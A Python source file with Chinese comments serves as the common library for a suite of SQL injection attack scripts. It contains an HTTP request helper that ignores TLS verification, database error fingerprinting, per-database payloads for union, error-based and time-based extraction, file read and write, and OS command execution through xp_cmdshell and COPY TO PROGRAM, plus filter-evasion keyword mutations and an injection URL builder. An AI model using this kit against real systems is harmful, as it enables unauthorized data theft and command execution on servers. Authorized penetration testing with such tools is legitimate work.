#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
sqli_common.py —— SQL 注入脚本库的共用底座
------------------------------------------------------------------
只干五件事：
  1. 发 HTTP 请求（GET/POST/JSON/原始报文重放/代理/超时），返回统一 Resp
  2. 认数据库：从响应里认报错指纹
  3. 备好 payload 库：按数据库分区
  4. 编码与变形：url / 双 url / hex / unicode / 注释
  5. 打印：彩色、对表、cp936 不炸

只用标准库（urllib），不装 requests，拷到任何机器都能跑。
"""
import sys, os, re, io, json, time, difflib, random, socket, ssl
import urllib.request, urllib.parse, urllib.error

# ---------- 控制台容错：Windows 默认 cp936，输出非 GBK 字符会崩 ----------
def _fix_stdout():
    for s in (sys.stdout, sys.stderr):
        try:
            s.reconfigure(errors="replace")
        except Exception:
            pass
_fix_stdout()

# ---------- 颜色（管道时自动关掉） ----------
_COLOR = sys.stdout.isatty() and os.environ.get("NO_COLOR") is None
def _c(code):
    return "\033[" + code + "m" if _COLOR else ""
GREEN, RED, YELLOW, BLUE, DIM, BOLD = _c("32"), _c("31"), _c("33"), _c("36"), _c("2"), _c("1")
RESET = "\033[0m" if _COLOR else ""
def color(code):
    """公开别名：color("2") 取暗色前缀（下划线版不会被 import * 导出）"""
    return _c(code)

def info(*a):
    print(BLUE + "[*]" + RESET, *a)
def ok(*a):
    print(GREEN + "[+]" + RESET, *a)
def bad(*a):
    print(RED + "[-]" + RESET, *a)
def warn(*a):
    print(YELLOW + "[!]" + RESET, *a)
def die(msg, code=2):
    bad(msg); sys.exit(code)

# ---------- 网络错误分类（连接被拒 / 超时 / DNS / 不可达 与 HTTP 4xx/5xx 严格区分） ----------
def classify_net_error(exc):
    """把 urllib 抛出的传输层异常归类：timeout | connection_refused | dns | unreachable | network。"""
    import socket
    s = (str(exc) or "").lower()
    if isinstance(exc, (socket.timeout, TimeoutError)) or "timed out" in s or "timeout" in s:
        return "timeout"
    if isinstance(exc, ConnectionRefusedError) or any(k in s for k in ("connection refused", "actively refused", "econnrefused", "10061")):
        return "connection_refused"
    if isinstance(exc, socket.gaierror) or any(k in s for k in ("name or service not known", "getaddrinfo", "nodename nor servname", "temporary failure in name resolution", "no such host", "errno -2", "errno -3")):
        return "dns"
    if any(k in s for k in ("network is unreachable", "no route to host", "host is down", "unreachable")):
        return "unreachable"
    return "network"

# ---------- 响应对象 ----------
class Resp:
    def __init__(self, status, headers, raw, elapsed, url, error_kind=None, error=None):
        self.status = status
        self.headers = headers or {}
        self.raw = raw or b""
        self.elapsed = elapsed
        self.url = url
        # status==0 时给出传输层错误分类（HTTP 4xx/5xx 走 status 本身，不进入这里）
        self.error_kind = error_kind
        self.error = error
    def header(self, name, default=None):
        """大小写无关地取响应头（HTTP 头名不区分大小写，直接 .get("content-type") 会漏）"""
        lname = str(name).lower()
        for k, v in self.headers.items():
            if str(k).lower() == lname:
                return v
        return default
    @property
    def text(self):
        enc = "utf-8"
        ct = (self.header("content-type") or "").lower()
        m = re.search(r"charset=([\w-]+)", ct)
        if m: enc = m.group(1)
        try:
            return self.raw.decode(enc, "replace")
        except Exception:
            return self.raw.decode("utf-8", "replace")
    @property
    def length(self):
        return len(self.raw)
    def has(self, *needles):
        t = self.text.lower()
        return any(str(n).lower() in t for n in needles)
    def sim(self, other):
        a, b = self.text, getattr(other, "text", str(other))
        if not a and not b: return 1.0
        return difflib.SequenceMatcher(None, a, b).ratio()
    def __repr__(self):
        return "<Resp %s %dB %.0fms>" % (self.status, self.length, self.elapsed * 1000)

# ---------- 发请求 ----------
# 默认请求头。Connection: close 是硬约束（不是偏好）：火绒等 WFP 过滤驱动会丢弃
# keep-alive 长连接上第 2 个及以后的响应，导致请求永久挂起。改动前先跑 tests/test_properties.py。
DEFAULT_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) sqli-kit/1.0",
    "Accept": "*/*",
    "Connection": "close",
}

def http(url, method="GET", params=None, data=None, headers=None, cookies=None,
         body=None, timeout=10, proxy=None, allow_redirects=True, retries=0):
    """params: dict|str|None   data: dict(表单)|str|bytes   body: 原样字节(优先级最高)"""
    if params:
        if isinstance(params, dict):
            qs = urllib.parse.urlencode(params, doseq=True)
        else:
            qs = str(params).lstrip("?")
        url = url + ("&" if "?" in url else "?") + qs
    h = dict(DEFAULT_HEADERS)
    if headers:
        for k, v in headers.items():
            h[k] = v
    if cookies:
        if isinstance(cookies, dict):
            h["Cookie"] = "; ".join("%s=%s" % (k, v) for k, v in cookies.items())
        else:
            h["Cookie"] = str(cookies)
    payload = None
    if body is not None:
        payload = body if isinstance(body, (bytes, bytearray)) else str(body).encode("utf-8")
    elif data is not None:
        if isinstance(data, dict):
            payload = urllib.parse.urlencode(data, doseq=True).encode("utf-8")
            h.setdefault("Content-Type", "application/x-www-form-urlencoded")
        elif isinstance(data, str):
            payload = data.encode("utf-8")
        else:
            payload = bytes(data)
        method = "POST" if method == "GET" else method
    req = urllib.request.Request(url, data=payload, headers=h, method=method.upper())

    handlers = []
    if proxy:
        handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    handlers.append(urllib.request.HTTPSHandler(context=ctx))
    opener = urllib.request.build_opener(*handlers)

    last = None
    for _ in range(retries + 1):
        t0 = time.time()
        try:
            with opener.open(req, timeout=timeout) as r:
                raw = r.read()
                return Resp(r.status, dict(r.headers), raw, time.time() - t0, url)
        except urllib.error.HTTPError as e:
            raw = e.read() if hasattr(e, "read") else b""
            return Resp(e.code, dict(e.headers or {}), raw, time.time() - t0, url)
        except Exception as e:
            last = e
            time.sleep(0.4)
    kind = classify_net_error(last) if last is not None else "network"
    if last is not None:
        bad("[net:%s] 请求失败: %s  (%s)" % (kind, url[:120], last))
    return Resp(0, {}, b"", 0.0, url, error_kind=kind, error=str(last) if last is not None else None)

def parse_raw_request(text):
    """把 Burp 里复制的原始报文拆成 dict：method/url(只给 host+path 时自动补 scheme)/headers/body"""
    lines = text.replace("\r\n", "\n").split("\n")
    if not lines or not lines[0].strip():
        raise ValueError("空报文")
    m = re.match(r"^([A-Z]+)\s+(\S+)\s+HTTP/", lines[0].strip())
    if not m:
        raise ValueError("第一行不是 METHOD /path HTTP/1.1")
    method, path = m.group(1), m.group(2)
    headers, body, i = {}, "", 1
    while i < len(lines) and lines[i].strip() != "":
        if ":" in lines[i]:
            k, v = lines[i].split(":", 1)
            headers[k.strip()] = v.strip()
        i += 1
    body = "\n".join(lines[i + 1:])
    host = headers.get("Host") or headers.get("host") or "127.0.0.1"
    scheme = "https" if re.search(r":443$", host) else "http"
    if not re.match(r"^https?://", path):
        path = scheme + "://" + host + (path if path.startswith("/") else "/" + path)
    return {"method": method, "url": path, "headers": headers, "body": body}

# ---------- 数据库指纹 ----------
DBMS_ERRORS = {
    "mysql":     [r"SQL syntax.*MySQL", r"Warning.*mysql_", r"check the manual that corresponds to your (MySQL|MariaDB)",
                  r"MySqlException", r"valid MySQL result", r"Unknown column '.*' in 'order clause'", r"XPATH syntax error"],
    "mssql":     [r"Microsoft OLE DB Provider for SQL Server", r"Unclosed quotation mark", r"Microsoft SQL Native Client",
                  r"SQLServer JDBC Driver", r"\bSqlException\b", r"Incorrect syntax near"],
    "postgres":  [r"PostgreSQL.*ERROR", r"Warning.*\Wpg_", r"valid PostgreSQL result", r"PSQLException", r"unterminated quoted string"],
    "oracle":    [r"ORA-\d{5}", r"Oracle error", r"quoted string not properly terminated", r"Oracle.*Driver"],
    # PHP PDO-SQLite / python sqlite3 / JDBC 的报错文本。注意 SQLSTATE[...] 前缀是 PDO 通用壳，
    # 不能拿它当 DB2 指纹：以前 db2 里有一条裸 "SQLSTATE"，导致所有 "no such table/column" 都被认成 db2。
    "sqlite":    [r"SQLite/JDBCDriver", r"SQLite\.Exception", r"sqlite3\.OperationalError", r"unrecognized token:",
                  r"System\.Data\.SQLite\.SQLiteException", r"no such (?:table|column|function|index|collation sequence):",
                  r"SELECTs to the left and right of UNION do not have the same number of result columns",
                  r'near ".*": syntax error', r"incomplete input", r"database disk image is malformed",
                  r"UNIQUE constraint failed", r"NOT NULL constraint failed"],
    "access":    [r"Microsoft JET Database Engine", r"Access Database Engine"],
    "db2":       [r"DB2 SQL error", r"SQLCODE[=:\s]-?\d+", r"com\.ibm\.db2"],
}
def guess_dbms(text):
    """返回命中的数据库名（小写），认不出返回 None"""
    for name, pats in DBMS_ERRORS.items():
        for p in pats:
            if re.search(p, text or "", re.I):
                return name
    return None

def is_db_error(text):
    """比 guess_dbms 更宽的“这是不是数据库报错”判据：认不出是哪家也算，网络失败不算。"""
    if guess_dbms(text):
        return True
    return bool(re.search(r"SQLSTATE\[[0-9A-Z]{5}\]|SQL syntax|syntax error|unrecognized token|"
                          r"no such (?:table|column|function)", text or "", re.I))

# ---------- payload 库 ----------
PAYLOADS = {
  "mysql": {
    "quote": ["'", '"', "\\", "')", "'))", "' -- -", "'#", "'/*"],
    "union_cols": "UNION SELECT {cols}-- -",
    "version": "SELECT VERSION()",
    "db": "SELECT DATABASE()",
    "user": "SELECT CONCAT(USER(),0x3a,CURRENT_USER())",
    "tables": "SELECT GROUP_CONCAT(table_name SEPARATOR 0x2c) FROM information_schema.tables WHERE table_schema=DATABASE()",
    "columns": "SELECT GROUP_CONCAT(column_name SEPARATOR 0x2c) FROM information_schema.columns WHERE table_name=0x{h}",
    "concat": "CONCAT({a},0x3a,{b})",
    "sleep": "SLEEP({s})",
    "sleep_alt": "BENCHMARK(5000000,MD5('a'))",
    "true": "AND 1=1", "false": "AND 1=2",
    "error": "AND extractvalue(1,concat(0x7e,({q})))",
    "error_alt": "AND updatexml(1,concat(0x7e,({q})),1)",
    "file_read": "LOAD_FILE('{p}')",
    "into_out": "INTO OUTFILE '{p}'",
  },
  "mssql": {
    "quote": ["'", '"', "')", "';--", "' WAITFOR DELAY '0:0:5'--"],
    "union_cols": "UNION SELECT {cols}--",
    "version": "SELECT @@VERSION",
    "db": "SELECT DB_NAME()",
    "user": "SELECT SYSTEM_USER",
    "tables": "SELECT STRING_AGG(name,',') FROM sys.tables",
    "columns": "SELECT STRING_AGG(name,',') FROM sys.columns WHERE object_id=OBJECT_ID('{t}')",
    "concat": "CONCAT({a},':',{b})",
    "sleep": "WAITFOR DELAY '0:0:{s}'",
    "true": "AND 1=1", "false": "AND 1=2",
    "error": "AND 1=CONVERT(int,(SELECT TOP 1 {q}))",
    "stacked": "; EXEC xp_cmdshell '{c}'--",
  },
  "postgres": {
    "quote": ["'", '"', "')", "';--"],
    "union_cols": "UNION SELECT {cols}--",
    "version": "SELECT version()",
    "db": "SELECT current_database()",
    "user": "SELECT current_user",
    "tables": "SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='public'",
    "columns": "SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='{t}'",
    "concat": "{a}||':'||{b}",
    "sleep": "SELECT pg_sleep({s})",
    "true": "AND 1=1", "false": "AND 1=2",
    "error": "AND 1=CAST(({q}) AS int)",
    "stacked": "; COPY (SELECT '') TO PROGRAM '{c}'--",
  },
  "sqlite": {
    "quote": ["'", '"', "')"],
    "union_cols": "UNION SELECT {cols}--",
    "version": "SELECT sqlite_version()",
    "db": "SELECT 'main'",
    "user": "SELECT 'sqlite'",
    "tables": "SELECT group_concat(name,',') FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%'",
    "columns": "SELECT group_concat(name,',') FROM pragma_table_info('{t}')",
    "concat": "{a}||':'||{b}",
    "sleep": "SELECT 1 FROM (SELECT sleep({s}))",   # 原生 sqlite 无 sleep，靠扩展
    "true": "AND 1=1", "false": "AND 1=2",
    "error": "AND 1=CAST(('x'||({q})) AS int)",
  },
  "oracle": {
    "quote": ["'", '"', "'))"],
    "union_cols": "UNION SELECT {cols} FROM dual--",
    "version": "SELECT banner FROM v$version WHERE ROWNUM=1",
    "db": "SELECT ora_database_name FROM dual",
    "user": "SELECT USER FROM dual",
    "tables": "SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY table_name) FROM user_tables",
    "concat": "{a}||':'||{b}",
    "sleep": "dbms_pipe.receive_message(('a'),{s})",
    "true": "AND 1=1", "false": "AND 1=2",
    "error": "AND 1=CTXSYS.DRITHSX.SN(user,(SELECT {q} FROM dual))",
  },
}
def payload(db, key, **kw):
    db = (db or "mysql").lower()
    tbl = PAYLOADS.get(db) or PAYLOADS["mysql"]
    v = tbl.get(key)
    if v is None:
        raise KeyError("payload 表里没有 %s.%s" % (db, key))
    if isinstance(v, list):
        return list(v)
    try:
        return v.format(**kw) if kw else v
    except KeyError:
        return v

def ncols_list(n, filler=None):
    """生成 UNION SELECT 的列清单；filler 可给 ['1','2','user()'] 之类"""
    if filler:
        return ",".join(str(filler[i] if i < len(filler) else "NULL") for i in range(n))
    return ",".join(str(i + 1) for i in range(n))

def hexlit(s):
    return "0x" + s.encode("utf-8").hex()

# ---------- 编码 ----------
def enc_url(s, times=1):
    for _ in range(times):
        s = urllib.parse.quote(s, safe="")
    return s
def enc_double(s):
    return enc_url(enc_url(s))
def enc_hex(s):
    return hexlit(s)
def enc_unicode(s):
    return "".join("\\u%04x" % ord(c) for c in s)
def enc_comment(s, step=2):
    """在关键字中间插内联注释：union select -> un/**/ion sel/**/ect"""
    out = []
    for i, ch in enumerate(s):
        out.append(ch)
        if i and i % step == 0 and not s[i].isspace():
            out.append("/**/")
    return "".join(out)

KEYWORD_MUTATIONS = [
    ("union select", ["UNION SELECT", "union/**/select", "/*!50000union*/ /*!50000select*/", "union%0aselect", "un||ion sel||ect"]),
    ("and ", ["AND ", "&&", "%26%26", "and/**/"]),
    ("or ", ["OR ", "||", "%7c%7c"]),
    ("space", ["%09", "%0a", "%0c", "/**/", "%23%0a"]),
    ("sleep", ["sleep", "SLEEP", "sl/**/eep", "benchmark"]),
]

# ---------- 相似度与判据 ----------
def sim(a, b):
    a = a.text if isinstance(a, Resp) else str(a)
    b = b.text if isinstance(b, Resp) else str(b)
    if not a and not b: return 1.0
    return difflib.SequenceMatcher(None, a, b).ratio()

def diff_len(a, b):
    a = a.length if isinstance(a, Resp) else len(str(a))
    b = b.length if isinstance(b, Resp) else len(str(b))
    return a - b

def now():
    return time.strftime("%H:%M:%S")

# ---------- 对表打印 ----------
def table(rows, heads=None, indent=0):
    if not rows:
        info("（空）"); return
    rows = [[("" if c is None else str(c)) for c in r] for r in rows]
    n = max(len(r) for r in rows)
    for r in rows:
        while len(r) < n: r.append("")
    heads = list(heads or []) + [""] * (n - len(heads or []))
    w = [max(len(heads[i]), *(len(r[i]) for r in rows)) for i in range(n)]
    pad = " " * indent
    if heads and any(heads):
        print(pad + "  ".join(BOLD + heads[i].ljust(w[i]) + RESET for i in range(n)))
        print(pad + "  ".join("-" * w[i] for i in range(n)))
    for r in rows:
        print(pad + "  ".join(r[i].ljust(w[i]) for i in range(n)))

def json_out(obj, path=None):
    s = json.dumps(obj, ensure_ascii=False, indent=2)
    if path:
        with io.open(path, "w", encoding="utf-8") as f:
            f.write(s + "\n")
        ok("已写出 %s" % path)
    else:
        print(s)

def save_text(path, text):
    with io.open(path, "w", encoding="utf-8") as f:
        f.write(text)
    ok("已写出 %s（%d 字节）" % (path, len(text.encode("utf-8"))))

# ---------- 小工具 ----------
# 下面 4 个原来在 12 个脚本里各抄了一份（build()/header 解析），改一次要改 12 处。
# 统一收口到这里；tests/test_properties.py 对它们有属性测试。
def build_inject_url(url, key, orig, payload, comment="", quote="", empty_left=False):
    """把 payload 接到参数 key 的原值后：orig + quote + [AND 1=2] + payload + comment。

    empty_left=True 会在 UNION 前插 ' AND 1=2 '：让左边原查询恒为 0 行，UNION 右边的行
    才能成为第一行（否则 LIMIT 0,1 / fetchone 会把原来匹配的那条记录取走，回显列看不到）。
    """
    u = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    head = (orig or "1") + quote + (" AND 1=2 " if empty_left else "")
    qs[key] = [head + payload + comment]
    return u._replace(query=urllib.parse.urlencode(qs, doseq=True)).geturl()

def parse_cli_headers(header_args=None, cookie=None):
    """--header 'K: V'（可多次）+ --cookie 合成请求头 dict"""
    hd = {}
    for h in (header_args or []):
        if ":" in h:
            k, v = h.split(":", 1)
            hd[k.strip()] = v.strip()
    if cookie:
        hd["Cookie"] = cookie
    return hd

def sqlite_ddl_columns(ddl):
    """从 SQLite 的 CREATE TABLE 语句里抠出列名（定义顺序）。

    处理：引号标识符、类型里的括号/逗号、表级约束(PRIMARY/UNIQUE/CHECK/FOREIGN/CONSTRAINT)。
    以前脚本用 split(",") 硬切，遇到 DECIMAL(10,2) 或表级约束就会切出假列名。
    """
    if not ddl:
        return []
    s = str(ddl)
    lo = s.find("(")
    if lo < 0:
        return []
    def _scan_pair(text, start, open_ch, close_ch):
        """返回 text[start] == open_ch 的配对 close_ch 下标（跳过引号内），找不到 -1"""
        depth, i, qch = 0, start, None
        while i < len(text):
            ch = text[i]
            if qch:
                if ch == qch:
                    if qch != "]" and i + 1 < len(text) and text[i + 1] == qch:
                        i += 2; continue
                    qch = None
            elif ch in "'\"`[":
                qch = "]" if ch == "[" else ch
            elif ch == open_ch:
                depth += 1
            elif ch == close_ch:
                depth -= 1
                if depth == 0:
                    return i
            i += 1
        return -1
    hi = _scan_pair(s, lo, "(", ")")
    if hi < 0:
        return []
    inner = s[lo + 1:hi]
    parts, buf, i, qch, depth = [], [], 0, None, 0
    while i < len(inner):
        ch = inner[i]
        if qch:
            buf.append(ch)
            if ch == qch:
                if qch != "]" and i + 1 < len(inner) and inner[i + 1] == qch:
                    buf.append(inner[i + 1]); i += 2; continue
                qch = None
        elif ch in "'\"`[":
            qch = "]" if ch == "[" else ch
            buf.append(ch)
        elif ch == "(":
            depth += 1; buf.append(ch)
        elif ch == ")":
            depth -= 1; buf.append(ch)
        elif ch == "," and depth == 0:
            parts.append("".join(buf)); buf = []
        else:
            buf.append(ch)
        i += 1
    parts.append("".join(buf))
    out = []
    for p in parts:
        p = p.strip()
        if not p:
            continue
        if p[0] in "\"`[":
            close = "]" if p[0] == "[" else p[0]
            end, k = -1, 1
            while k < len(p):
                if p[k] == close:
                    if close != "]" and k + 1 < len(p) and p[k + 1] == close:
                        k += 2; continue
                    end = k; break
                k += 1
            name = p[1:end] if end > 0 else p[1:]
        else:
            # 按空白或 '(' 切第一段：check(c IN ...) 的 token 是 check，不是 check(c
            name = re.split(r"[\s(]", p, 1)[0].strip("'")
        if not name or name.upper() in ("PRIMARY", "UNIQUE", "CHECK", "FOREIGN", "CONSTRAINT"):
            continue
        out.append(name)
    return out

def chunk(lst, n):
    for i in range(0, len(lst), n):
        yield lst[i:i + n]

def rand_tag(k=6):
    return "".join(random.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(k))

def find_in(text, pattern, group=1):
    m = re.search(pattern, text or "", re.S)
    return m.group(group) if m else None

if __name__ == "__main__":
    info("sqli_common 自检")
    ok("数据库指纹: 试 mysql 报错 → %s" % guess_dbms("You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version"))
    ok("payload(mysql, version) = %s" % payload("mysql", "version"))
    ok("列清单 n=3 → %s" % ncols_list(3))
    ok("hex('abc') = %s" % hexlit("abc"))
    ok("单引号 url 编码 = %s" % enc_url("'"))
